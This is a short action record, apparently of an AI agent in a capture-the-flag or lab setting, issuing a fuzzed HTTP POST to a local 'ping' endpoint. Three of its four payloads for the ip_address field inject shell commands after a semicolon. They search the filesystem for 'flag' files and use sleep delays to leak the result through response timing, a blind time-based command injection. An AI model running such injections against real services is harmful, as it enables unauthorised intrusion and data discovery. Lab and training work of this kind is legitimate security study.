# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"ip_address":"{{params(payload)}}"},"fuzztag":true,"max-requests":4,"method":"POST","timeout":20,"url":"http://127.0.0.1:32835/ping","variables":{"payload":["127.0.0.1","127.0.0.1; if find / -maxdepth 2 -name 'flag*' \u003e/dev/null 2\u003e\u00261; then sleep 2; fi; sleep 2","127.0.0.1; sleep 2; if find / -maxdepth 2 -name 'flag*' \u003e/dev/null 2\u003e\u00261; then sleep 4; fi","127.0.0.1; if grep -rqi flag / --include='*.txt' -l \u003e/dev/null 2\u003e\u00261; then sleep 4; fi"]}},"identifier":"validate_find_semantics"}
```

